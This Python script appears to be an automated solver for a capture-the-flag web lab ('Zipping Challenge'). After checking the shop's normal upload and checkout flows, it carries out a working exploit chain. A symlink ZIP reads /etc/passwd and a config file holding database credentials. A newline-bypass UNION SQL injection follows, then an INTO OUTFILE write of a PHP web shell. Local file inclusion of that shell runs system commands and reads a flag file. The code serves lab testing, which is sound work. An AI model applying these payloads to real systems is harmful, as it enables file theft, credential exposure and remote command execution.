#!/usr/bin/env python3
"""Black-box HTTP client for the three real Zipping Challenge paths."""
import io
import http.cookiejar
import os
import re
import stat
import urllib.error
import urllib.parse
import urllib.request
import uuid
import zipfile

BASE = os.environ.get("TARGET_URL", "http://zipping-target:8080").rstrip("/")
STAGE = os.environ.get("ZIPPING_STAGE", "execution")
if STAGE not in {"archive", "broken", "execution"}:
    raise SystemExit("ZIPPING_STAGE must be archive, broken or execution")
FLAGS = {name: os.environ[f"EXPECTED_FLAG_{name[-2:]}"] for name in ("flag01", "flag02", "flag03")}
assert all(re.fullmatch(r"TTP\{[a-z2-7]{16}\}", value) for value in FLAGS.values())
assert len(set(FLAGS.values())) == 3
opener = urllib.request.build_opener()


def get(path):
    with opener.open(BASE + path, timeout=20) as response:
        return response.status, response.read().decode("utf-8", "replace")


def upload_zip(name, data):
    boundary = "----zipping" + uuid.uuid4().hex
    body = (
        "--" + boundary + "\r\n"
        'Content-Disposition: form-data; name="zip_file"; filename="' + name + '"\r\n'
        "Content-Type: application/zip\r\n\r\n"
    ).encode() + data + ("\r\n--" + boundary + "--\r\n").encode()
    request = urllib.request.Request(BASE + "/upload.php", data=body, headers={
        "Content-Type": "multipart/form-data; boundary=" + boundary})
    with opener.open(request, timeout=30) as response:
        return response.status, response.read().decode("utf-8", "replace")


def archive_with_symlink(target):
    output = io.BytesIO()
    with zipfile.ZipFile(output, "w", compression=zipfile.ZIP_STORED) as archive:
        info = zipfile.ZipInfo("portfolio.pdf")
        info.create_system = 3
        info.external_attr = (stat.S_IFLNK | 0o777) << 16
        archive.writestr(info, target)
    return output.getvalue()


def leak(target):
    status, response = upload_zip("resume.zip", archive_with_symlink(target))
    assert status == 200 and "uploaded successfully" in response, response[-1300:]
    match = re.search(r'href="(/uploads/[a-f0-9]{32}/portfolio\.pdf)"', response)
    assert match, response[-1000:]
    _, contents = get(match.group(1))
    return contents


print("[1/13] Recon public watch shop and careers upload")
_, home = get("/")
assert "ZIPPING" in home and "/shop/" in home
_, form = get("/upload.php")
assert 'name="zip_file"' in form and "ZIP archive" in form

print("[2/13] Normal careers upload accepts one PDF inside a ZIP")
_, item = get("/shop/index.php?page=product&id=1")
assert "Classic Leather" in item
valid = io.BytesIO()
with zipfile.ZipFile(valid, "w") as archive:
    archive.writestr("resume.pdf", b"%PDF-1.4" + bytes([10]) + b"% Normal resume submission" + bytes([10]) + b"%%EOF" + bytes([10]))
_, uploaded = upload_zip("resume.zip", valid.getvalue())
assert "Your CV was uploaded successfully." in uploaded
resume_link = re.search(r'href="(/uploads/[a-f0-9]{32}/resume[.]pdf)"', uploaded)
assert resume_link, uploaded[-1000:]
_, stored_resume = get(resume_link.group(1))
assert "%PDF-1.4" in stored_resume and "Normal resume submission" in stored_resume

invalid = io.BytesIO()
with zipfile.ZipFile(invalid, "w") as archive:
    archive.writestr("plain.txt", "not a PDF")
_, rejected = upload_zip("resume.zip", invalid.getvalue())
assert "must have a .pdf extension" in rejected
print("PASS: normal careers upload publishes the submitted PDF and rejects non-PDF archives")


# Exercise the actual normal ecommerce workflow independently of exploit routes.
shopper = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
def shop(path, fields=None):
    headers = {}
    data = None
    if fields is not None:
        data = urllib.parse.urlencode(fields).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    with shopper.open(urllib.request.Request(BASE + path, data=data, headers=headers), timeout=15) as res:
        return res.status, res.geturl(), res.read().decode("utf-8", "replace")

print("[3/13] Cart quantity update, removal and order checkout")
_, _, cart_empty = shop("/cart.php")
assert "Your cart is empty" in cart_empty
_, _, cart_added = shop("/cart.php", {"action": "add", "product_id": "1", "quantity": "2"})
assert "Classic Leather" in cart_added and "$378.00" in cart_added
_, _, cart_again = shop("/cart.php")
assert "$378.00" in cart_again, "Session cart did not persist"
_, _, cart_updated = shop("/cart.php", {"action": "update", "product_id": "1", "quantity": "3"})
assert "$567.00" in cart_updated, "Cart quantity update did not recalculate the subtotal"
_, _, cart_removed = shop("/cart.php", {"action": "remove", "product_id": "1"})
assert "Your cart is empty" in cart_removed, "Cart removal did not remove the product"
_, _, cart_added = shop("/cart.php", {"action": "add", "product_id": "1", "quantity": "2"})
assert "$378.00" in cart_added
_, _, checkout_form = shop("/checkout.php")
assert "Request your order" in checkout_form and 'name="email"' in checkout_form
_, receipt_url, receipt_page = shop("/checkout.php", {
    "name": "Taylor Nguyen", "email": "customer@example.org", "address": "18 Bay Road, Unit 3"
})
assert "/order.php?receipt=" in receipt_url
assert "Order received" in receipt_page and "Classic Leather" in receipt_page
assert "$378.00" in receipt_page and "Taylor Nguyen" in receipt_page
receipt_path = urllib.parse.urlsplit(receipt_url)
_, _, saved_receipt = shop(receipt_path.path + "?" + receipt_path.query)
assert "Order received" in saved_receipt and "$378.00" in saved_receipt
_, _, empty_again = shop("/cart.php")
assert "Your cart is empty" in empty_again, "Checkout did not clear session cart"
print("PASS: real cart add/update/remove, price calculation, MariaDB order and receipt lookup")

if STAGE == "archive":
    print("[4/13] Use a real Unix symlink in a ZIP archive")
    passwd = leak("/etc/passwd")
    assert "root:x:0:0:" in passwd

    print("[5/13] Archive Exposure: read the real application configuration")
    config = leak("/var/www/html/shop/config.php")
    assert FLAGS["flag01"] in config
    assert "SHOP_DB_HOST" in config and "SHOP_DB_PASSWORD" in config
    print("PASS: Archive Exposure Flag retrieved from the actual PHP configuration")
    print("PASS: Archive Exposure completed from a fresh target instance")
    raise SystemExit(0)

print("[6/13] Confirm the product-detail input filter rejects obvious SQL syntax")
try:
    _, ordinary = get("/shop/index.php?" + urllib.parse.urlencode({
        "page": "product", "id": "100' UNION SELECT 1,2,3,4,5,6,7,8-- -1"
    }))
except urllib.error.HTTPError as error:
    ordinary = error.read().decode()
assert "TIME IS EVERYTHING." in ordinary and "COLLECTION / WATCHES" not in ordinary

print("[8/13] Broken Query: use the newline bypass to query a hidden MariaDB record")
expression = "(SELECT note FROM internal_notes WHERE id=1)"
injection = "\n100' UNION SELECT 1," + expression + ",3,4,5,6,7,8-- -1"
_, union = get("/shop/index.php?" + urllib.parse.urlencode({
    "page": "product", "id": injection
}))
assert FLAGS["flag02"] in union
print("PASS: Broken Query Flag retrieved from the real internal_notes table")
if STAGE == "broken":
    print("PASS: Broken Query completed from a fresh target instance")
    raise SystemExit(0)

print("[9/13] Confirm the database FILE privilege with a real OUTFILE write")
uid = uuid.uuid4().hex[:10]
path = "/dev/shm/zipping-" + uid + ".php"
php = '<?php if(isset($_GET["cmd"])) system($_GET["cmd"]); ?>'
payload_hex = php.encode().hex()
sql = "\n100' UNION SELECT 0x" + payload_hex + ",2,3,4,5,6,7,8 INTO OUTFILE '" + path + "'-- -1"
_, response = get("/shop/index.php?" + urllib.parse.urlencode({
    "page": "product", "id": sql
}))
assert "Product does not exist!" in response or "Collection" in response

print("[10/13] File to Execution: include the database-created PHP file through the real LFI")
url = "/shop/index.php?" + urllib.parse.urlencode({"page": path[:-4], "cmd": "id"})
_, command_output = get(url)
assert "uid=33(www-data)" in command_output, command_output[-700:]

print("[11/13] Verify execution is the ordinary Web service account")
url = "/shop/index.php?" + urllib.parse.urlencode({"page": path[:-4], "cmd": "whoami"})
_, whoami = get(url)
assert "www-data" in whoami

print("[12/13] Retrieve the final execution-stage Flag")
url = "/shop/index.php?" + urllib.parse.urlencode({
    "page": path[:-4], "cmd": "cat /home/rektsu/user.txt"
})
_, final = get(url)
assert FLAGS["flag03"] in final
print("PASS: File to Execution Flag retrieved through PHP LFI as www-data")
print("PASS: File to Execution completed from a fresh target instance")
